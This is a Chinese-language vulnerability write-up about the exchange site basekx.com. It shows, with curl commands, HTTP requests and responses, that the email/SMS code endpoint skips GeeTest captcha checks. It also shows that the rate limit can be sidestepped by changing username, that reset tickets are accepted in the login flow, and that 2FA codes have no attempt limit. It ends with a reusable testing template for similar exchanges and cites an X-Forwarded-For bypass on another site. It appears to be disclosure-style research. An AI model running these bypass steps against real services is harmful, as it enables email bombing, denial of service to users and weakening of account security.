# basekx /uc/p/verify/code 发码接口 GeeTest v4 前置可空/伪造绕过

## 0. 结论速览

| 观察点 | 现象 | 含义 |
|---|---|---|
| `POST /uc/p/verify/code`（`judgeToken=` 空串） | 200 / 38B `{"code":0,"msg":"success","data":true}` | 服务端未校验 GeeTest v4 票据 |
| `judgeToken=00000000-0000-0000-0000-000000000000` | 同样 200 / 38B success | 不是"空串特例"，任意值均可 |
| 收件人用不存在域 `@<nonexistent>.invalid` | 同样 success | 无收件人存在性区分 |
| 同一 username 第 ~10 次 | 200 / 61B `{"code":-1,"msg":"Too many requests. Please try again in one hour","data":null}` | 存在小时级配额 |
| 换全新 username 立即再发 | success | 限频键 = username，不是 IP |
| `POST /uc/p/reset/first` 签发的 prefixAuth 用于 `POST /uc/p/login/second` | 有效 | 跨流程票据混用 |
| `login/second` 连投 17 次随机 6 位码 | 17/17 → 200 / 58B `{"code":-1,"msg":"Verification of code fails"}` | 无次数提示、无 429、无锁定、票据不过期 |
| 对照：同账号 `login/first` 第 5 次错口令 | `Too many wrong attempts. Try again in 30 minutes.` | 口令侧有锁定，二次因子侧没有 |

## 1. 前置条件

- `https://www.basekx.com:443` 可达。
- 零账号、零 Cookie、零 judgeToken（A 段）；C 段需要一个自控已注册账号 + 一次真实 GeeTest 解出的 judgeToken。
- 本机存在系统代理/TUN 时必须 `curl --noproxy '*'`（或 `requests trust_env=False`），否则 TLS 被中间层改写会得到假阴性。
- 串行发送，间隔 ≥0.55s；只对自控/一次性邮箱施压，避免消耗真实用户配额。

## 2. A 段：判发码接口是否真校验 GeeTest

基线（空票）：

```http
POST /uc/p/verify/code HTTP/1.1
Host: www.basekx.com
Content-Type: application/x-www-form-urlencoded
platform: web
version: 3.1.2
tenantId: 1

username=<SELF_TEST_EMAIL>&judgeToken=&smsType=SMS
```

```bash
curl -sS --noproxy '*' -D - -X POST 'https://www.basekx.com/uc/p/verify/code' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'platform: web' -H 'version: 3.1.2' -H 'tenantId: 1' \
  --data 'username=<SELF_TEST_EMAIL>&judgeToken=&smsType=SMS'
```

期望（缺陷成立）：`HTTP 200`，38 字节 `{"code":0,"msg":"success","data":true}`。

交叉验证（排除空串特例）：把 `judgeToken` 换成固定全零 UUID：

```bash
--data 'username=<SELF_TEST_EMAIL>&judgeToken=00000000-0000-0000-0000-000000000000&smsType=SMS'
```

仍 success ⇒ 该参数完全未被消费。

**阴性对照（必做，防止把"接口本来就无前置"误报成绕过）：**
`/uc/p/name/judge`、`/uc/p/login/first`、`/uc/p/reset/first` 在 geetest 四元组无效时分别返回 73B / 120B 的拒绝体。只有 `/uc/p/verify/code` 放行，说明这是发码链路唯一漏检点，而不是全站无 captcha。

## 3. B 段：判限频维度

对同一 username 连续发送，第 9~10 次左右：

```
HTTP 200
{"code":-1,"msg":"Too many requests. Please try again in one hour","data":null}
```

随即换一个全新 username（同出口 IP、同一秒）：

```
HTTP 200
{"code":0,"msg":"success","data":true}
```

⇒ 配额键是 username，攻击者换目标地址即可持续发送；同时也意味着**无凭据第三方可消耗某个真实账号的小时配额**（邮件轰炸/正常用户发不出码）。

## 4. C 段：二次验证面（prefixAuth 跨流程复用 + 无尝试次数限制）

1) 用自控账号从 reset 流程取票：

```http
POST /uc/p/reset/first HTTP/1.1
Host: www.basekx.com
Content-Type: application/x-www-form-urlencoded

username=<SELF_TEST_EMAIL>&telCountryCode=86&judgeToken=<一次有效 GeeTest 票>
```

```json
HTTP 200
{"code":-10021,"msg":"<uuid>#<email>_1","data":"<masked-email>"}
```

`msg` 里的 `<uuid>#<email>_1` 即 prefixAuth。

2) 把该 prefixAuth 直接投给登录第二步（跨流程混用）：

```http
POST /uc/p/login/second HTTP/1.1
Host: www.basekx.com
Content-Type: application/x-www-form-urlencoded

prefixAuth=<uuid>#<email>_1&googleCode=000000
```

- 票据有效 → `200 / 58B {"code":-1,"msg":"Verification of code fails","data":null}`
- 票据无效/过期 → `200 / 120B "Verification timeout..."`
  （用这条区分「票有效但码错」与「票失效」，是本段最重要的判据）

3) 连投 17 次随机 6 位码：17/17 均为 58B，逐字一致，耗时 0.66~0.78s，无剩余次数提示、无 429、无账号锁定，prefixAuth 始终有效。

4) 对照口令侧：同账号 `POST /uc/p/login/first` 第 5 次错口令即 `Too many wrong attempts. Try again in 30 minutes.`

⇒ 二次因子（GA/TOTP）缺少与口令一致的尝试次数控制，且 reset 票据可用于 login 流程。

## 5. 危害与边界

- 直接危害：GeeTest v4 前置对发码链路失效 → 任意邮箱可被无凭据触发发码；按 username 的配额可被第三方消耗（对受害者是拒绝服务式影响）。
- 组合面：若已确认同目标的 GA 种子泄露/可重绑面（同栈条目 basekx GA 自绑、reset 票据跨流程可用），可能形成"跳过口令进入二次验证"的登录链；需自建已绑 GA 账号闭环验证后再升级评级。
- 明确不成立的部分：TOTP 6 位 / 30s 窗口，纯在线穷举实际可行性低，**不要**据此声称 6 位码可被爆破。
- 未证实项：本轮自建邮箱未收到邮件（mail.tm 0 封，api.mail.tm 后被平台拦截），故"success"仅能证明接口放行，不能证明投递成功。

## 6. 换目标复用

同模板（Spring Cloud Gateway + UAA 的 `/uc/p/*` 交易所）通用判型三步：

1. 裸 POST `/uc/p/verify/code`，`judgeToken` 置空 → 看是否 `code:0 success`；
2. 置为固定全零 UUID 复测 → 排除空串特例；
3. 对同一 username 连发 10 次看是否按 username 限频（换 username 是否立即恢复）。

同栈已有实例对照：`bitxex.cloud` 的同端点是通过伪造 `X-Forwarded-For` 绕过**按 IP 的频控**（judgeToken 仍要求有效），与本条"judgeToken 根本不校验"是两个不同根因，勿混为一条。